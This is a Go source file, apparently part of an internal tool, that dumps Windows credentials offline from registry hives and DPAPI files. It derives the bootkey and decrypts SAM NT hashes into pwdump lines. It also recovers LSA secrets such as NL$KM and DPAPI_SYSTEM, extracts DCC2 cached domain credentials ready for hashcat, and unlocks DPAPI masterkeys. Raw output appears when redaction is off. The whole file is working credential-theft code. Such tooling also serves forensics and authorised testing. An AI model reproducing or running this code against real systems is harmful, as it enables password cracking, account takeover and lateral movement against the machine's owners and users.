package vmloot

import (
	"encoding/binary"
	"encoding/hex"
	"fmt"
	"strconv"
	"strings"
	"unicode/utf16"

	"internal/sync-mesh/pkg/dpapi"
	"internal/sync-mesh/pkg/harvest"
	"internal/sync-mesh/pkg/vmloot/hive"
)

// emptyLM is the canonical "no LM hash" placeholder used in pwdump output.
const emptyLM = "aad3b435b51404eeaad3b435b51404ee"

// SAMHash is one recovered local account NT hash.
type SAMHash struct {
	User   string `json:"user"`
	RID    uint32 `json:"rid"`
	NT     string `json:"nt,omitempty"`     // hex; redacted to a mask unless --no-redact
	Pwdump string `json:"pwdump,omitempty"` // user:rid:LM:NT::: (only when not redacted)
}

// LSASecret is one recovered LSA secret (name + size; value gated by redaction).
type LSASecret struct {
	Name string `json:"name"`
	Size int    `json:"size"`
	Hex  string `json:"hex,omitempty"` // only when --no-redact
}

// MasterKeyInfo is one located DPAPI masterkey file and its unlock status.
type MasterKeyInfo struct {
	Path     string `json:"path"`
	GUID     string `json:"guid"`
	Unlocked bool   `json:"unlocked"`
	KeyHex   string `json:"key,omitempty"` // 64-byte key hex; only when --no-redact
}

// HiveSecrets is everything recoverable from the three registry hives.
type HiveSecrets struct {
	BootKey  string      `json:"bootkey"`
	SAM      []SAMHash   `json:"sam,omitempty"`
	LSA      []LSASecret `json:"lsa,omitempty"`
	DCC2     []string    `json:"dcc2,omitempty"`
	Warnings []string    `json:"warnings,omitempty"`

	// DPAPI_SYSTEM halves — used to unlock machine masterkeys. Never serialised.
	MachineHalf []byte `json:"-"`
	UserHalf    []byte `json:"-"`
}

// ExtractHiveSecrets derives the bootkey from SYSTEM and recovers SAM NT hashes,
// LSA secrets, and DCC2 records from SAM/SECURITY — all offline, reusing the
// KAT-verified SILPH crypto in pkg/harvest. When redact is true (the default),
// hash/secret material is masked; only names/sizes and hashcat-ready DCC2 records
// are returned. security may be nil (SAM-only extraction).
func ExtractHiveSecrets(system, sam, security []byte, redact bool) (*HiveSecrets, error) {
	res := &HiveSecrets{}

	bootKey, err := bootKeyFromSystem(system)
	if err != nil {
		return nil, fmt.Errorf("bootkey: %w", err)
	}
	res.BootKey = mask(hex.EncodeToString(bootKey), redact)

	if len(sam) > 0 {
		if err := extractSAM(res, bootKey, sam, redact); err != nil {
			res.Warnings = append(res.Warnings, "sam: "+err.Error())
		}
	}
	if len(security) > 0 {
		if err := extractSecurity(res, bootKey, security, redact); err != nil {
			res.Warnings = append(res.Warnings, "security: "+err.Error())
		}
	}
	return res, nil
}

// bootKeyFromSystem resolves the current control set and assembles the bootkey
// from the four LSA subkey class-names.
func bootKeyFromSystem(system []byte) ([]byte, error) {
	h, err := hive.Open(system)
	if err != nil {
		return nil, err
	}
	cs := currentControlSet(h)
	lsaPath := cs + `\Control\Lsa`
	classes := make([]string, 4)
	for i, sub := range []string{"JD", "Skew1", "GBG", "Data"} {
		k, err := h.OpenKey(lsaPath + `\` + sub)
		if err != nil {
			return nil, fmt.Errorf("open Lsa\\%s: %w", sub, err)
		}
		cls, err := k.ClassName()
		if err != nil {
			return nil, fmt.Errorf("class Lsa\\%s: %w", sub, err)
		}
		classes[i] = cls
	}
	return harvest.DeriveBootKey(classes[0], classes[1], classes[2], classes[3])
}

// currentControlSet reads Select\Current, mapping it to ControlSet00N. Defaults
// to ControlSet001 when Select is absent.
func currentControlSet(h *hive.Hive) string {
	if sel, err := h.OpenKey("Select"); err == nil {
		if data, _, err := sel.Value("Current"); err == nil && len(data) >= 4 {
			return fmt.Sprintf("ControlSet%03d", binary.LittleEndian.Uint32(data[:4]))
		}
	}
	return "ControlSet001"
}

func extractSAM(res *HiveSecrets, bootKey, sam []byte, redact bool) error {
	h, err := hive.Open(sam)
	if err != nil {
		return err
	}
	acct, err := h.OpenKey(`SAM\Domains\Account`)
	if err != nil {
		return fmt.Errorf("open Account: %w", err)
	}
	fVal, _, err := acct.Value("F")
	if err != nil {
		return fmt.Errorf("read F: %w", err)
	}
	hbk, err := harvest.SAMHashedBootKey(bootKey, fVal)
	if err != nil {
		return fmt.Errorf("hashed bootkey: %w", err)
	}
	users, err := h.OpenKey(`SAM\Domains\Account\Users`)
	if err != nil {
		return fmt.Errorf("open Users: %w", err)
	}
	for _, name := range users.SubkeyNames() {
		rid64, err := strconv.ParseUint(name, 16, 32)
		if err != nil {
			continue // "Names" and non-RID subkeys
		}
		rid := uint32(rid64)
		uk, err := users.Subkey(name)
		if err != nil {
			continue
		}
		v, _, err := uk.Value("V")
		if err != nil {
			continue
		}
		hashStruct, username, ok := parseVUserRecord(v)
		if !ok {
			continue
		}
		nt, err := harvest.DecryptUserHash(hbk, rid, hashStruct, true)
		if err != nil {
			continue // no stored NT hash for this account
		}
		ntHex := hex.EncodeToString(nt)
		sh := SAMHash{User: username, RID: rid, NT: mask(ntHex, redact)}
		if !redact {
			sh.Pwdump = fmt.Sprintf("%s:%d:%s:%s:::", username, rid, emptyLM, ntHex)
		}
		res.SAM = append(res.SAM, sh)
	}
	return nil
}

// parseVUserRecord extracts the encrypted NT-hash struct and account name from a
// SAM "V" record (offsets relative to the 0xCC data base — the documented SAM V
// layout, matching pkg/harvest's live path).
func parseVUserRecord(v []byte) (hashStruct []byte, username string, ok bool) {
	const base = 0xCC
	if len(v) < base {
		return nil, "", false
	}
	unOff := int(binary.LittleEndian.Uint32(v[0x0c:0x10])) + base
	unLen := int(binary.LittleEndian.Uint32(v[0x10:0x14]))
	username = utf16LE(v, unOff, unLen)

	ntOff := int(binary.LittleEndian.Uint32(v[0xa8:0xac])) + base
	ntLen := int(binary.LittleEndian.Uint32(v[0xac:0xb0]))
	if ntLen == 0 || ntOff < 0 || ntOff+ntLen > len(v) {
		return nil, username, false
	}
	return v[ntOff : ntOff+ntLen], username, true
}

func extractSecurity(res *HiveSecrets, bootKey, security []byte, redact bool) error {
	h, err := hive.Open(security)
	if err != nil {
		return err
	}
	polK, err := h.OpenKey(`Policy\PolEKList`)
	if err != nil {
		return fmt.Errorf("open PolEKList (legacy pre-Vista hive unsupported): %w", err)
	}
	polData, _, err := polK.Value("")
	if err != nil {
		return fmt.Errorf("read PolEKList: %w", err)
	}
	lsaKey, err := harvest.LSAKeyFromPolEKList(bootKey, polData)
	if err != nil {
		return fmt.Errorf("derive LSA key: %w", err)
	}

	var nlkm []byte
	secretsK, err := h.OpenKey(`Policy\Secrets`)
	if err == nil {
		for _, sname := range secretsK.SubkeyNames() {
			ck, err := h.OpenKey(`Policy\Secrets\` + sname + `\CurrVal`)
			if err != nil {
				continue
			}
			cv, _, err := ck.Value("")
			if err != nil || len(cv) == 0 {
				continue
			}
			secret, err := harvest.DecryptLSASecretModern(lsaKey, cv)
			if err != nil {
				continue
			}
			switch sname {
			case "NL$KM":
				nlkm = secret
			case "DPAPI_SYSTEM":
				// version(4) + machine(20) + user(20)
				if len(secret) >= 44 {
					res.MachineHalf = append([]byte(nil), secret[4:24]...)
					res.UserHalf = append([]byte(nil), secret[24:44]...)
				}
			}
			ls := LSASecret{Name: sname, Size: len(secret)}
			if !redact {
				ls.Hex = hex.EncodeToString(secret)
			}
			res.LSA = append(res.LSA, ls)
		}
	}

	// DCC2 from the security cache.
	if nlkm != nil {
		if cacheK, err := h.OpenKey("Cache"); err == nil {
			iter := 10240
			if data, _, err := cacheK.Value("NL$IterationCount"); err == nil && len(data) >= 4 {
				v := int(binary.LittleEndian.Uint32(data[:4]))
				if v > 10240 {
					iter = v &^ 0x3ff
				} else if v > 0 {
					iter = v * 1024
				}
			}
			for _, vn := range cacheK.ValueNames() {
				if vn == "NL$Control" || vn == "NL$IterationCount" || vn == "" {
					continue
				}
				rec, _, err := cacheK.Value(vn)
				if err != nil || len(rec) < 96 || isZero(rec[:96]) {
					continue
				}
				d, err := harvest.DecryptDCC2(nlkm, rec, iter)
				if err != nil {
					continue
				}
				res.DCC2 = append(res.DCC2, harvest.FormatDCC2(d))
			}
		}
	}
	return nil
}

// UnlockMasterKeyFiles parses each DPAPI masterkey file and attempts an offline
// unlock with the DPAPI_SYSTEM halves (machine then user). files maps a display
// path to the raw file bytes.
func UnlockMasterKeyFiles(files map[string][]byte, machineHalf, userHalf []byte, redact bool) []MasterKeyInfo {
	var out []MasterKeyInfo
	for path, b := range files {
		mk, err := dpapi.ParseMasterKeyFile(b)
		if err != nil {
			out = append(out, MasterKeyInfo{Path: path})
			continue
		}
		info := MasterKeyInfo{Path: path, GUID: mk.Guid}
		for _, half := range [][]byte{machineHalf, userHalf} {
			if len(half) == 0 {
				continue
			}
			if key, err := mk.UnlockWithSystemKey(half); err == nil {
				info.Unlocked = true
				if !redact {
					info.KeyHex = hex.EncodeToString(key)
				}
				break
			}
		}
		out = append(out, info)
	}
	return out
}

// mask replaces all but the first/last 4 chars of a hex string with "…" unless
// redaction is off.
func mask(hexStr string, redact bool) string {
	if !redact {
		return hexStr
	}
	if len(hexStr) <= 8 {
		return "…"
	}
	return hexStr[:4] + "…" + hexStr[len(hexStr)-4:]
}

func isZero(b []byte) bool {
	for _, x := range b {
		if x != 0 {
			return false
		}
	}
	return true
}

func utf16LE(b []byte, off, byteLen int) string {
	if off < 0 || byteLen <= 0 || off+byteLen > len(b) {
		return ""
	}
	u := make([]uint16, byteLen/2)
	for i := range u {
		u[i] = binary.LittleEndian.Uint16(b[off+2*i:])
	}
	return strings.TrimRight(string(utf16.Decode(u)), "\x00")
}
